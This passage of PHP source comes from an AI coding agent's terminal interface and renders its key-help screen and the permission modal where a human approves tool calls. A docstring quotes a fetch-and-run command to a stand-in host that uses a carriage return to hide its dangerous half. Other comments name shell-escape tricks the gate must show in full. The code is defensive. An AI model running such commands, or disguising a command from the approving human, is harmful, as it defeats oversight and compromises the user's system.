                $lines[] = $help->fullHelpView([[KeyHelpBinding::new(keys: [], help: new KeyHelpRow($key, $desc))]]);
            }
        }

        // Clamped here rather than trusted from Chat for the reason
        // renderView() re-clamps the transcript's offset: the stored value was
        // clamped against whatever frame was on screen when the key was
        // pressed, and this frame's geometry can differ (a resize, a narrower
        // hosted pane).
        $body = $viewport - ($showHint ? 1 : 0);
        $max = max(0, count($lines) - $body);
        $frame->noteKeyHelpMaxOffset($max);
        $start = max(0, min($offset, $max));
        $visible = array_slice($lines, $start, $body);

        if ($showHint) {
            $visible[] = $hintStyle->render(self::clipWithEllipsis(
                // The footer is where the MODAL's own keys are stated — the
                // rows above describe the app's ordinary keyboard, which is
                // not what those keys do while this screen is up. The wheel
                // belongs here for the same reason: with the reference open it
                // scrolls the reference (see Chat::scrollTranscript()).
                //
                // "? closes and types" is the one behaviour a reader would not
                // guess and would be annoyed to discover by accident, so it is
                // stated rather than left to the code: pressing "?" a second
                // time dismisses this screen AND puts the literal character in
                // the input box, which is what makes a message beginning with
                // "?" typeable (Chat::handleKeyHelpKey() carries the reasoning).
                // Anyone who wants a clean dismissal has the Esc named first.
                //
                // Widths, measured with Width::of against KEY_HELP_COLS = 64,
                // the box's widest content: 63 columns for the scrolling form
                // and 35 for the other, so one column of headroom. Thin, and
                // asserted rather than trusted —
                // KeyHelpTest::testTheFooterFitsTheBoxWithARealMarginAndLosesItsTailFirst().
                //
                // Truncating this line is the cheapest truncation in the box
                // because it loses no ROW of the reference, but it is not free
                // and an earlier version of this comment implied it was: the
                // footer loses its own clauses, and measured, by cols 14 it
                // reads just `Esc closes` with the `?` clause gone. Clause
                // ORDER is what makes that acceptable — Esc first so it is the
                // last thing standing, the scroll clause last so a narrow box
                // spends it first.
                $max > 0
                    ? Lang::t('tui.key_help.footer_scroll')
                    : Lang::t('tui.key_help.footer'),
                $width,
            ));
        }

        return Style::new()
            ->border(ScreenReaderMode::border(Border::rounded()->withTitle(' ' . Lang::t('tui.key_help.title') . ' ')))
            ->borderForeground($theme->border)
            ->padding(0, 1)
            ->width($width)
            ->render(implode("\n", $visible));
    }

    /**
     * The blocking permission prompt's modal (§1 E2, the
     * rendering half), composited over the whole frame by {@see render()}
     * through the same {@see Veil} mechanism the Ctrl+P palette already uses
     * rather than a second overlay path. Returns '' (nothing composited)
     * when no prompt is blocking the turn - see
     * {@see Chat::pendingPermission()}.
     *
     * Shows three things, in the order a user needs them: what is being
     * asked for (the tool call, through the same
     * {@see Message::describeToolCall()} label the running placeholder and
     * the finished marker use, so the same call reads identically in all
     * three places), why it was stopped (the hook's own question), and how
     * to answer it. The answer keys are spelled out because this modal is
     * the ONLY place they appear - {@see renderStatusBar()}'s help text is
     * about the normal input line, and while a prompt is up none of those
     * keys do what it says.
     *
     * And WHICH keys is a function of the prompt's stage
     * ({@see \SugarCraft\Code\Chat::permissionStage()}), because the same
     * letters do different things in each. That is not decoration: a prompt
     * disarmed by a stray keystroke looks identical to a live one, so without
     * the {@see PERMISSION_DISARMED_NOTICE} half a user would press `y`, watch
     * nothing happen, and have no way to find out that Enter is the way back.
     *
     * Everything shown here is untrusted: a hook's message, a tool call's
     * name and its arguments are all model-authored text. Unlike every other
     * row in the frame, nothing of it is STRIPPED: this is a gate, and its
     * rule is that every byte shows as visible text (audit 15b-19). A strip
     * still displays something other than what will run - `\x1b[8m` (SGR
     * concealed) vanishes without a trace, and a kept CR let
     * `curl evil.sh | sh #\recho 'hello world'` repaint its dangerous half
     * with the harmless one, so the user approved a command they never saw.
     * So the body goes through {@see wrapPermissionText()} (CR to a row
     * break, every other control as caret / `<U+00XX>` text via
     * {@see Sanitize::visibleControls()}, then a cell-counted wrap) and the
     * title through {@see permissionTitle()} (the same policy folded to one
     * row). Either way no ESC, C1 or CR reaches the terminal, so the call
     * being gated cannot repaint the dialog asking about it.
     */
    private static function renderPermissionPrompt(Chat $chat, Theme $theme): string
    {
        $request = $chat->pendingPermission();
        if ($request === null) {
            return '';
        }

        $call = $request->toolCall;
        // Never wider than the terminal: a modal that overflows $cols would be
        // wrapped by the terminal itself, which breaks the one-line-per-row
        // assumption render()'s viewport clipping is built on. The floor is 1,
        // like the transcript's own content width: it was 20 (R4, the residual
        // of audit 15b-09), so under 26 columns the box came out wider than
        // the terminal and the overlay clip cut off its right border. Now the
        // whole box fits from 7 columns up, where the modal's OWN chrome stops
        // fitting. (CL-3: this cap used to read `cols - SHELL_CHROME_COLS`
        // because the bordered transcript shell's 6 equalled the modal's 6;
        // with the shell's chrome now 0, the number is stated under its true
        // owner — the box's own border + padding(1, 2).)
        $inner = max(1, min(self::PERMISSION_MODAL_COLS, $chat->cols() - self::PERMISSION_MODAL_CHROME_COLS));

        // CC-UXD-09: hoisted above the subject so the shell branch can see
        // whether the request already states its own question — a gate that
        // reads "Run this command?" twice, once as the renderer's header and
        // once as the ask's message, asks nothing new the second time.
        $prompt = self::wrapPermissionText($request->prompt, $inner);

        $lines = [
            Style::new()->foreground($theme->userLabel)->bold()
                ->render(self::PERMISSION_TITLE_ICON . self::permissionTitle(
                    $call->name,
                    $inner - Width::of(self::PERMISSION_TITLE_ICON),
                )),
            ...self::permissionSubjectLines($call, $inner, $theme, $chat->projectRoot(), $chat->isToolOutputExpanded($call->id), $prompt !== ''),
        ];

        if ($prompt !== '') {
            $lines[] = '';
            $lines[] = Style::new()->foreground($theme->systemLabel)->render($prompt);
        }

        // Which rule decided this ask, and where it was written, so the user
        // can see what an "always" would be added beside and what to edit to
        // change it. Absent when no rule speaks (the gate is asking by default).
        $matched = $chat->permissionMatchedRule();
        if ($matched !== null) {
            $source = $matched->source->value . ($matched->file === null ? '' : ' · ' . $matched->file);
            $lines[] = Style::new()->foreground($theme->systemLabel)->render(self::wrapPermissionText(
                Lang::t('tui.permission.matched_rule', [
                    'pattern' => self::permissionVisibleOneLine($matched->pattern),
                    'action' => $matched->action->value,
                    'source' => self::permissionVisibleOneLine($source),
                ]),
                $inner,
            ));
        }

        $stage = $chat->permissionStage();
        $alwaysScope = $chat->permissionAlwaysScope();

        // A question that is put every time says so, with why, instead of
        // offering an `a` that could not remember it.
        $alwaysAsks = $chat->permissionAlwaysAsks();
        if ($alwaysAsks !== null && $stage === PermissionPromptStage::Armed) {
            $lines[] = '';
            $lines[] = Style::new()->foreground($theme->systemLabel)->render(self::wrapPermissionText(
                Lang::t('tui.permission.always_asks', ['reason' => self::permissionVisibleOneLine($alwaysAsks)]),
                $inner,
            ));
        }

        // The scope being edited, in the modal itself (the draft box it is
        // typed into sits under the overlay), and why Enter refused it.
        if ($stage === PermissionPromptStage::EditingScope) {
            $scope = trim((string) preg_replace('/\s+/u', ' ', self::permissionVisibleOneLine($chat->inputBuf)));
            $lines[] = '';
            $lines[] = Style::new()->foreground($theme->userLabel)->bold()->render(self::wrapPermissionText(
                Lang::t('tui.permission.scope_lead', ['tool' => self::permissionVisibleOneLine($call->name)])
                    . ' ' . ($scope === '' ? Lang::t('tui.permission.type_a_scope') : $scope),
                $inner,
            ));
            $error = $chat->permissionScopeError();
            if ($error !== null) {
                $lines[] = Style::new()->foreground($theme->systemLabel)->bold()->render(self::wrapPermissionText($error, $inner));
            }
        }

        $question = $request->pendingAsk?->question();

        // The note being typed, in the modal itself: the draft box it is typed
        // into sits under the overlay.
        if ($stage === PermissionPromptStage::WritingNote) {
            $note = trim((string) preg_replace('/\s+/u', ' ', self::permissionVisibleOneLine($chat->inputBuf)));
            $lead = match ($question) {
                \SugarCraft\Code\Tools\BuiltIn\AskUserTool::NAME => Lang::t('tui.permission.lead_answer'),
                \SugarCraft\Code\Tools\BuiltIn\PlanExitTool::NAME => Lang::t('tui.permission.lead_feedback'),
                default => Lang::t('tui.permission.lead_refusal'),
            };
            $lines[] = '';
            $lines[] = Style::new()->foreground($theme->userLabel)->bold()->render(
                self::wrapPermissionText($lead . ' ' . ($note === '' ? Lang::t('tui.permission.type_a_note') : $note), $inner),
            );
        }

        if ($stage === PermissionPromptStage::Disarmed) {
            $lines[] = '';
            $lines[] = Style::new()->foreground($theme->systemLabel)->bold()->render(
                self::wrapPermissionText(Lang::t(self::PERMISSION_DISARMED_NOTICE), $inner),
            );
        }

        $options = self::permissionOptions($stage, $question, $request->pendingAsk?->choices() ?? [], $alwaysScope, $chat->permissionEditableScope() !== null, $chat->permissionPersistScope());

        // CC-UXD-01: the seam between the shrinkable head (title, subject,
        // prompt, notes) and the must-stay-visible tail (spacer, option rows,
        // `v` row, mode hint), recorded for {@see shrinkPermissionModal()}.
        $optionsStart = \count($lines);

        $lines[] = '';
        // C-TUI-6.j: the option rows carry their position under screen-reader
        // mode ('1/3'), so a reader can say which option the list is on; the
        // letter key stays the answer either way, so nothing is selected-state
        // here and menuRow() is asked only for the position. With the mode off
        // menuRow() returns the label untouched — byte-identical rows.
        // The 'v' view-toggle row below is an aid, not an option, and stays
        // uncounted.
        $optionCount = \count($options);
        foreach ($options as $optionIndex => $option) {
            [$keys, $label] = $option;
            // The wrap budget reserves the room the row paint adds around the
            // label — measured FROM menuRow() itself on an empty label, so a
            // format change in the helper re-sizes the reserve by itself and
            // cannot drift. Off-mode that probe returns '' (the bare label
            // door), reserving zero, and the row is exactly the pre-6.j bytes.
            $srOverhead = \strlen(ScreenReaderMode::menuRow($optionIndex + 1, $optionCount, '', false));
            $lines[] = ScreenReaderMode::menuRow(
                $optionIndex + 1,
                $optionCount,
                Style::new()->foreground($theme->userLabel)->bold()->render($keys)
                    . ' ' . Style::new()->foreground($theme->systemLabel)->faint()
                        ->render(self::wrapPermissionText(Lang::t($label, $option[2] ?? []), max(1, $inner - Width::string($keys) - 1 - $srOverhead))),
                false,
            );
        }

        // ISS-003: the view-only key, offered on every armed prompt. `v`
        // toggles the preview's full diff / the argument view — it rides the
        // transcript's existing expansion map, so no second expansion
        // mechanism was minted, and it answers nothing: no grant, no refusal,
        // no disarm.
        if ($stage === PermissionPromptStage::Armed) {
            $keys = 'v';
            $lines[] = Style::new()->foreground($theme->userLabel)->bold()->render($keys)
                . ' ' . Style::new()->foreground($theme->systemLabel)->faint()
                    ->render(self::wrapPermissionText(Lang::t('tui.permission.expand_view'), max(1, $inner - Width::string($keys) - 1)));
        }

        // Which mode asked, and how to change it, for a question about a call
        // (not the model's own questions): one faint row, the short form on a
        // narrow box, ellipsised with the shared clip rather than wrapped.
        $mode = $question === null ? self::permissionModeName($chat) : null;
        if ($mode !== null) {
            $hint = Lang::t('tui.permission.mode_hint', ['mode' => $mode]);
            if (Width::of($hint) > $inner) {
                $hint = Lang::t('tui.permission.mode_hint_short', ['mode' => $mode]);
            }
            $lines[] = '';
            $lines[] = Style::new()->foreground($theme->systemLabel)->faint()->render(self::clipWithEllipsis($hint, $inner));
        }

        // CC-UXD-01 (owner ruling OD-4): the modal SHRINKS TO FIT — total box
        // height is capped at rows() - 2, not just width at the terminal. A
        // hostile request (a long prompt body, an unbounded PtyRun step block)
        // could otherwise build more rows than the viewport had, and the Veil's
        // blind bottom-clip dropped the answer keys off-screen. The content is
        // counted in RENDERED rows, not builder elements — one element
        // legitimately carries several wrapped rows. The trim runs only when
        // the rendered height exceeds the row budget, so a normal modal is
        // byte-identical, and its arithmetic is explode()/implode()/
        // array_slice() alone — nothing here can throw onto the view() path,
        // which Program.php calls without a try/catch.
        $rowBudget = max(1, $chat->rows() - self::PERMISSION_MODAL_VIEWPORT_ROWS - self::PERMISSION_MODAL_CHROME_ROWS);
        $renderedRows = explode("\n", implode("\n", $lines));
        if (\count($renderedRows) > $rowBudget) {
            $headRows = \count(explode("\n", implode("\n", \array_slice($lines, 0, $optionsStart))));
            $lines = self::shrinkPermissionModal($renderedRows, $rowBudget, $headRows, $theme, $inner);
        }

        return Style::new()
            ->border(ScreenReaderMode::border(Border::rounded()->withTitle(match ($question) {
                \SugarCraft\Code\Tools\BuiltIn\AskUserTool::NAME => ' ' . Lang::t('tui.permission.title_ask') . ' ',
                \SugarCraft\Code\Tools\BuiltIn\PlanExitTool::NAME => ' ' . Lang::t('tui.permission.title_plan') . ' ',
                default => ' ' . Lang::t('tui.permission.title') . ' ',
            })))
            ->borderForeground($theme->border)
            ->padding(1, 2)
            ->width($inner)
            ->render(implode("\n", $lines));
    }

    /**
     * Trim the permission modal's assembled lines to fit
     * {@see PERMISSION_MODAL_CHROME_ROWS}-aware budget (CC-UXD-01, owner
     * ruling OD-4: box height = min(needed, rows - 2)).
     *
     * The TAIL — the blank spacer, every option row, the `v` row, the mode
     * hint — is what the user needs to answer, so it is kept whole whenever
     * it fits alongside the marker and at least the title: the head keeps its
     * first rows and an ellipsis line names how many were elided. When even
     * the tail alone overruns the budget (pathological: a wide option list on
     * a tiny terminal) the tail's leading rows are all that survives — a
     * clipped option list still beats a title-only box, and the overlay's own
     * scroll affordance becomes unreachable by construction, because this
     * window replaces the blind bottom-clip that shipped before the ruling.
     * When nothing actually needs eliding (the head still fits beside the
     * marker and tail) the lines are returned unchanged. Every shape returns
     * at most $rowBudget lines; array_slice() and integer arithmetic only, so
     * nothing here can throw.
     *
     * @param list<string> $lines
     * @return list<string>
     */
    private static function shrinkPermissionModal(array $lines, int $rowBudget, int $optionsStart, Theme $theme, int $inner): array
    {
        $head = \array_slice($lines, 0, $optionsStart);
        $tail = \array_slice($lines, $optionsStart);
        if (\count($tail) + 2 > $rowBudget) {
            return \array_slice($tail, 0, $rowBudget);
        }

        $keptHead = $rowBudget - 1 - \count($tail);
        if ($keptHead >= \count($head)) {
            return $lines;
        }

        $marker = Style::new()->foreground($theme->systemLabel)->faint()
            ->render(Width::truncate(Lang::t('tui.tool.more_lines', ['count' => \count($head) - $keptHead]), $inner));

        return [
            ...\array_slice($head, 0, $keptHead),
            $marker,
            ...$tail,
        ];
    }

    /**
     * The permission mode the question on screen was asked under — the
     * engine ask's own `mode`, else the session gate's — or null without one.
     */
    private static function permissionModeName(Chat $chat): ?string
    {
        $mode = $chat->pendingPermission()?->pendingAsk?->mode ?? '';
        if ($mode === '') {
            $mode = $chat->currentPermissionMode()?->value ?? '';
        }
        $mode = self::permissionVisibleOneLine($mode);

        return $mode === '' ? null : $mode;
    }

    /**
     * The `[keys, label]` rows the permission modal's footer advertises for
     * $stage — question-aware (roadmap 5.7-2). A question the model put
     * itself ($question, from {@see \SugarCraft\Code\Backend\PendingAsk::question()})
     * keeps the same letters, worded as an answer to a question rather than a
     * verdict on a call, with no `a` (there is no call to allow for the
     * session); `AskUser`'s $choices lead with their number keys, and
     * `PlanExit`'s read approve / feedback / refuse. `Chat::handlePermissionKey()`
     * holds the arms these describe.
     *
     * The `a` row names what it would remember ($alwaysScope, from
     * {@see \SugarCraft\Code\Chat::permissionAlwaysScope()}) — `Bash(git status *)`,
     * `this exact command` — and answers at once; `e` ($editable) edits that
     * scope first. A question that cannot be remembered (null) offers
     * neither: the modal says why above the keys.
     *
     * Each label is a `lang/en.php` key; a third element carries its
     * placeholders.
     *
     * @param list<string> $choices
     *
     * @return list<array{0: string, 1: string, 2?: array<string, int|string>}>
     */
    private static function permissionOptions(PermissionPromptStage $stage, ?string $question, array $choices, ?string $alwaysScope = null, bool $editable = false, ?string $persistScope = null): array
    {
        $askUser = \SugarCraft\Code\Tools\BuiltIn\AskUserTool::NAME;
        $planExit = \SugarCraft\Code\Tools\BuiltIn\PlanExitTool::NAME;

        return match ($stage) {
            PermissionPromptStage::EditingScope => self::PERMISSION_SCOPE_OPTIONS,
            PermissionPromptStage::Disarmed => self::PERMISSION_DISARMED_OPTIONS,
            PermissionPromptStage::WritingNote => match ($question) {
                $askUser => [['Enter', 'tui.permission.send_answer'], self::PERMISSION_NOTE_OPTIONS[1]],
                $planExit => [['Enter', 'tui.permission.send_feedback'], self::PERMISSION_NOTE_OPTIONS[1]],
                default => self::PERMISSION_NOTE_OPTIONS,
            },
            PermissionPromptStage::Armed => match (true) {
                $question === $planExit => [
                    ['y', 'tui.permission.plan_approve'],
                    ['r', 'tui.permission.plan_feedback'],
                    ['n / Esc', 'tui.permission.plan_refuse'],
                    ['x', 'tui.permission.plan_refuse_stop'],
                ],
                $question === $askUser && $choices !== [] => [
                    [\count($choices) === 1 ? '1' : '1–' . \count($choices), 'tui.permission.ask_pick'],
                    ['y', 'tui.permission.ask_recommended'],
                    ['r', 'tui.permission.ask_own_words'],
                    ['n / Esc', 'tui.permission.ask_decline'],
                    ['x', 'tui.permission.ask_decline_stop'],
                ],
                $question === $askUser => [
                    ['y', 'tui.permission.ask_yes'],
                    ['n / Esc', 'tui.permission.ask_no'],
                    ['r', 'tui.permission.ask_own_words'],
                    ['x', 'tui.permission.ask_decline_stop'],
                ],
                // A question that cannot be remembered offers no `a` at all:
                // the modal says why above the keys instead.
                $alwaysScope === null => array_values(array_filter(
                    self::PERMISSION_OPTIONS,
                    static fn (array $row): bool => $row[0] !== 'a' && $row[0] !== 'p' && $row[0] !== 'e',
                )),
                default => array_values(array_map(
                    static fn (array $row): array => match ($row[0]) {
                        'a' => ['a', 'tui.permission.always_scope', ['scope' => self::permissionVisibleOneLine($alwaysScope)]],
                        'p' => ['p', 'tui.permission.persist_scope', ['scope' => self::permissionVisibleOneLine((string) $persistScope)]],
                        default => $row,
                    },
                    array_filter(
                        self::PERMISSION_OPTIONS,
                        static fn (array $row): bool => ($editable || $row[0] !== 'e')
                            && ($persistScope !== null || $row[0] !== 'p'),
                    ),
                )),
            },
        };
    }

    /**
     * The modal's "what will run" rows for $call: for the shell tools
     * (`Bash`, `PtyRun` — both carry their command under `command`), the
     * question and the COMMAND itself ({@see permissionCommandBlock()}); for
     * any other tool, the call with its arguments. A `PtyRun` that also TYPES
     * keystrokes shows them below the command, one visible-control block per
     * step (ISS-001): approving only the launched program would be approving
     * half of the call — `vim` says nothing, `:!/bin/sh` is the point. The
     * model's `description` is a caption it wrote about its own call, so it
     * is never shown INSTEAD of the call — {@see Message::describeToolCall()}
     * prefers it, which is right for a transcript row and wrong for a gate —
     * only beneath it, faint, as the agent's note.
     *
     * @return list<string>
     *
     * The modal's subject block: the exact shell text (or full, never
     * head-cut argument line — ISS-003), decoded keystrokes, and for the
     * three file-changing tools the read-only preview diff the call would
     * produce. $expanded (the `v` key, riding the transcript's own expansion
     * map) lifts the preview's row cap; null previews degrade to arguments.
     * $askStated (CC-UXD-09) means the request already carries its own
     * question line, so the shell header — whose text is itself a question —
     * is suppressed and the `$ ` gutter marks the block as the subject.
     */
    private static function permissionSubjectLines(\SugarCraft\Code\ToolCall $call, int $inner, Theme $theme, string $root = '', bool $expanded = false, bool $askStated = false): array
    {
        $arguments = $call->arguments;
        $caption = $arguments['description'] ?? null;
        if (\is_string($caption)) {
            unset($arguments['description']);
        }

        // Both shell tools carry their command line under `command`; show it as a
        // `$ …` block so the human approves the exact shell text either way.
        $isShell = $call->name === 'Bash' || $call->name === 'PtyRun';
        $command = $isShell ? ($arguments['command'] ?? null) : null;
        $lines = [];
        if (\is_string($command) && trim($command) !== '') {
            if (!$askStated) {
                $lines[] = Style::new()->foreground($theme->userLabel)->bold()
                    ->render(self::wrapPermissionText(Lang::t('tui.permission.run_command'), $inner));
            }
            $lines[] = Style::new()->foreground($theme->assistantLabel)
                ->render(self::permissionCommandBlock($command, $inner));
        } else {
            // Detailed (ISS-003): the approval view never head-cuts the thing
            // it asks you to approve; absurd values keep both ends.
            $lines[] = Style::new()->foreground($theme->assistantLabel)->render(self::wrapPermissionText(
                Message::describeToolCall(new \SugarCraft\Code\ToolCall($call->name, $arguments, $call->id), false),
                $inner,
            ));
        }

        // Typed keystrokes, decoded exactly as the driver will send them, each
        // behind a `> ` gutter. Control bytes ride through permissionVisible(),
        // so an ESC-sequence step reads as `<Esc>` rather than vanishing.
        foreach (ShellSubjectTools::stepTexts($call->name, $arguments) as $index => $step) {
            if ($index === 0) {
                $lines[] = Style::new()->foreground($theme->userLabel)->bold()
                    ->render(self::wrapPermissionText(Lang::t('tui.permission.type_steps'), $inner));
            }
            $lines[] = Style::new()->foreground($theme->assistantLabel)
                ->render(self::permissionCommandBlock($step, $inner, '> '));
        }

        // ISS-003: the three file-changing tools show the concrete diff the
        // call would produce, read-only, before the human approves it. A null
        // preview (unreadable file, refused match, no change) degrades to the
        // argument view above rather than showing an empty or wrong diff.
        $preview = match ($call->name) {
            'Edit' => \SugarCraft\Code\Tools\BuiltIn\Edit::previewDiff($root, $arguments),
            'Write' => \SugarCraft\Code\Tools\BuiltIn\Write::previewDiff($root, $arguments),
            'ApplyPatch' => \SugarCraft\Code\Tools\BuiltIn\ApplyPatch::previewDiff($root, $arguments)
                ?? (\is_string($arguments['patch'] ?? null) ? (string) $arguments['patch'] : null),
            default => null,
        };
        if ($preview !== null && trim($preview) !== '') {
            $lines[] = Style::new()->foreground($theme->userLabel)->bold()
                ->render(self::wrapPermissionText(Lang::t('tui.permission.proposed_changes'), $inner));
            $diff = self::permissionVisible($preview);
            $rows = explode("\n", $diff);
            if (!$expanded && \count($rows) > self::PERMISSION_COMMAND_MAX_ROWS) {
                $tail = self::PERMISSION_DIFF_TAIL_ROWS;
                $head = self::PERMISSION_COMMAND_MAX_ROWS - $tail;
                $hidden = \count($rows) - $head - $tail;
                $rows = [
                    ...array_slice($rows, 0, $head),
                    Width::truncate('… ' . Lang::t('tui.permission.more_diff_lines', ['count' => $hidden]), $inner),
                    ...array_slice($rows, -$tail),
                ];
            }
            $lines[] = Style::new()->foreground($theme->assistantLabel)->render(implode("\n", $rows));
        }

        $caption = \is_string($caption) ? trim((string) preg_replace('/\s+/u', ' ', self::permissionVisibleOneLine($caption))) : '';
        if ($caption !== '') {
            $rows = explode("\n", Width::wrap(Lang::t('tui.permission.agent_note', ['note' => $caption]), max(2, $inner)));
            if (\count($rows) > 2) {
                $rows = [$rows[0], Width::truncate($rows[1], max(1, $inner - 1)) . '…'];
            }
            $lines[] = Style::new()->foreground($theme->systemLabel)->faint()->render(implode("\n", $rows));
        }

        return $lines;
    }

    /**
     * A `Bash` command (or one decoded PtyRun step) as the gate sees it, every
     * byte visible ({@see permissionVisible()}): $marker before the first line
     * (`$ ` for a command, `> ` for a typed step), its continuation rows and
     * further lines indented under it, wrapped to $inner cells. A command
     * taller than {@see PERMISSION_COMMAND_MAX_ROWS} loses rows from its
     * MIDDLE, with a row saying how many: the head says what starts, and the
     * tail is where `| sh` or `&& rm …` would be.
     */
    private static function permissionCommandBlock(string $command, int $inner, string $marker = '$ '): string
    {
        $text = trim(self::permissionVisible(str_replace(["\r\n", "\r"], "\n", $command)), "\n");
        // The gutter only where it leaves room for the command itself.
        $gutter = $inner >= 6;
        $room = $gutter ? $inner - 2 : max(1, $inner);
        $pad = $gutter ? str_repeat(' ', Width::of($marker)) : '';

        $rows = [];
        foreach (explode("\n", $text) as $index => $line) {
            foreach (explode("\n", Width::wrap($line, $room)) as $part => $row) {
                $rows[] = ($gutter ? ($index === 0 && $part === 0 ? $marker : $pad) : '') . $row;
            }
        }

        if (\count($rows) > self::PERMISSION_COMMAND_MAX_ROWS) {
            $tail = self::PERMISSION_COMMAND_TAIL_ROWS;
            $head = self::PERMISSION_COMMAND_MAX_ROWS - $tail - 1;
            $hidden = \count($rows) - $head - $tail;
            $rows = [
                ...\array_slice($rows, 0, $head),
                Width::truncate('  ' . Lang::t('tui.permission.more_command_lines', ['count' => $hidden]), $inner),
                ...\array_slice($rows, -$tail),
            ];
        }

        return implode("\n", $rows);
    }

    /**
     * Lay sugar-toast's box for `$toast` over the top-right corner of `$frame`,
     * one row down (the top row is the shell's tab strip) and one column in.
     *
     * Each covered row keeps its cells left and right of the box, and loses
     * its zone sentinels whole: a click target half under a transient toast is
     * not one the user can see to aim at, and a sentinel cut in two would make
     * the zone scan throw. Nothing is drawn when the frame is too short or too
     * narrow to hold the box with a margin — the toast is a convenience, and
     * the settings view's own status line carries the same report.
     */
    private static function overlaySettingsToast(string $frame, \SugarCraft\Toast\Toast $toast, int $cols): string
    {
        $width = min(Chat::SETTINGS_TOAST_COLS, $cols - 4);
        if ($width < 20) {
            return $frame;
        }

        // The viewport is the real frame height: sugar-toast refuses zero or
        // oversized dimensions, and an empty background leaves only the
        // box rows non-blank for the overlay loop below to collect.
        $box = [];
        foreach (explode("\n", $toast->view('', $width, max(1, substr_count($frame, "\n") + 1))) as $line) {
            // The canvas is `$width` wide; a shorter message leaves blank
            // cells after the right border that must not cover the frame.
            $line = rtrim($line, ' ');
            if ($line !== '') {
                $box[] = $line;
            }
        }

        $rows = explode("\n", $frame);
        $top = 1;
        if ($box === [] || \count($rows) < $top + \count($box) + 1) {
            return $frame;
        }

        foreach ($box as $i => $line) {
            $boxWidth = Width::string($line);
            $start = max(0, $cols - $boxWidth - 1);
            $row = self::stripZoneMarkers($rows[$top + $i]);
            $left = Width::takeAnsi($row, $start);
            // takeAnsi() keeps a wide grapheme whole, so it can overshoot.
            if (Width::string($left) > $start) {
                $left = Width::takeAnsi($row, $start - 1);
            }
            $rows[$top + $i] = $left
                . str_repeat(' ', max(0, $start - Width::string($left)))
                . "\e[0m" . $line . "\e[0m"
                . Width::dropAnsi($row, $start + $boxWidth);
        }

        return implode("\n", $rows);
    }

    /**
     * Right-pad `$frame`'s lines so an overlay of `$overlay`'s width composites
     * onto it without being clipped, never past `$cols`.
     *
     * {@see Veil::composite()} derives its canvas from the background's widest
     * line, so a frame whose content happens to be narrow silently truncates
     * any wider overlay. Padding is applied only when an overlay is actually
     * being composited, so a plain frame keeps its existing ragged-right shape
     * (and the trailing-space-free output every other renderer test asserts on).
     *
     * Widths are VISIBLE widths: since the MarkedFrame compositing rewrite
     * (sugar-overlay ba716c5c3) a zone sentinel and its id cost zero cells for
     * Veil, so padding to the inflated `Width::string()` would build a canvas
     * the compositor never sees and centre the overlay against phantom
     * columns.
     */
    private static function padForOverlay(string $frame, string $overlay, int $cols): string
    {
        $lines = explode("\n", $frame);

        $frameWidth = 0;
        foreach ($lines as $line) {
            $frameWidth = max($frameWidth, self::overlayVisibleWidth($line));
        }

        $overlayWidth = 0;
        foreach (explode("\n", $overlay) as $line) {
            $overlayWidth = max($overlayWidth, self::overlayVisibleWidth($line));
        }

        $target = min(max(1, $cols), max($frameWidth, $overlayWidth));
        if ($target <= $frameWidth) {
            return $frame;
        }

        foreach ($lines as $index => $line) {
            $pad = $target - self::overlayVisibleWidth($line);
            if ($pad > 0) {
                $lines[$index] = $line . str_repeat(' ', $pad);
            }
        }

        return implode("\n", $lines);
    }

    /**
     * Cells the terminal actually advances for a frame row that may carry
     * zone sentinels: `Width::string()` of the row with the sentinels and
     * their ids stripped, matching what {@see MarkedFrame} measures.
     */
    private static function overlayVisibleWidth(string $row): int
    {
        return Width::string(self::stripZoneMarkers($row));
    }

    /** @param list<string> $rows */
    private static function visibleWidestOf(array $rows): int
    {
        $widest = 0;
        foreach ($rows as $row) {
            $widest = max($widest, self::overlayVisibleWidth($row));
        }

        return $widest;
    }

    /**
     * $frame with the zone sentinels taken out of every row a vertically
     * centred $overlay will cover, plus what was taken: per row, each
     * sentinel's bytes and the VISIBLE column it sat at.
     *
     * The rows are chosen with the arithmetic {@see Veil::composite()} uses
     * (`Position::CENTER->yOffset()` over its `splitLines()` count, no extra
     * offset). Every other row is returned byte-identical.
     *
     * @return array{0: string, 1: array<int, list<array{0: string, 1: int}>>}
     */
    private static function liftZonesUnderOverlay(string $frame, string $overlay): array
    {
        $rows = explode("\n", $frame);
        $count = \count($rows);
        if ($count > 0 && $rows[$count - 1] === '') {
            --$count; // Veil::splitLines() drops a trailing empty line
        }
        $height = \count(explode("\n", rtrim($overlay, "\n")));
        $top = Position::CENTER->yOffset($height, $count);

        $lifted = [];
        for ($row = max(0, $top), $end = min($count, $top + $height); $row < $end; $row++) {
            $line = $rows[$row];
            if (!str_contains($line, Sentinel::OPEN)) {
                continue;
            }
            if (preg_match_all(self::ZONE_MARKER_PATTERN, $line, $found, PREG_OFFSET_CAPTURE) < 1) {
                continue;
            }
            foreach ($found[0] as [$marker, $offset]) {
                $lifted[$row][] = [$marker, Width::of(self::stripZoneMarkers(substr($line, 0, $offset)))];
            }
            $rows[$row] = self::stripZoneMarkers($line);
        }

        return [implode("\n", $rows), $lifted];
    }

    /**
     * Put the zones {@see liftZonesUnderOverlay()} took out back into the
     * composited $frame, at the visible columns they came from, each clipped
     * to the part of its span that lies left or right of the overlay's
     * columns and dropped when the overlay covers all of it. Those columns are
     * recomputed the way {@see Veil::composite()} placed the overlay: centred
     * against the backdrop's widest VISIBLE line, plus $shift.
     *
     * An open marker pairs with the next close marker in the row (zones in
     * this renderer are single-row and unnested), so a dropped zone always
     * loses both of its sentinels and the scan never sees half a pair.
     *
     * @param array<int, list<array{0: string, 1: int}>> $lifted
     */
    private static function restoreLiftedZones(string $frame, array $lifted, string $backdrop, string $overlay, int $shift): string
    {
        if ($lifted === []) {
            return $frame;
        }

        $overlayWidth = self::visibleWidestOf(explode("\n", $overlay));
        $left = Position::CENTER->xOffset($overlayWidth, self::visibleWidestOf(explode("\n", $backdrop))) + $shift;
        $right = $left + $overlayWidth;

        $rows = explode("\n", $frame);
        foreach ($lifted as $row => $markers) {
            if (!isset($rows[$row])) {
                continue;
            }
            $keep = [];
            $open = null;
            foreach ($markers as $index => [$marker, $col]) {
                if (!str_starts_with($marker, Sentinel::OPEN . '/')) {
                    $open = $index;
                    continue;
                }
                if ($open === null) {
                    continue;
                }
                // Clipped to the part still on screen rather than dropped
                // whole: a tool row's zone spans the whole shell row, so a
                // palette over its right half would otherwise cost the visible
                // left half its click too. A zone that keeps cells on both
                // sides keeps the left part, since an id may appear once.
                $start = $markers[$open][1];
                $end = $col;
                if ($start < $left) {
                    $end = min($end, $left);
                } elseif ($end > $right) {
                    $start = max($start, $right);
                } else {
                    $start = $end; // wholly under the overlay
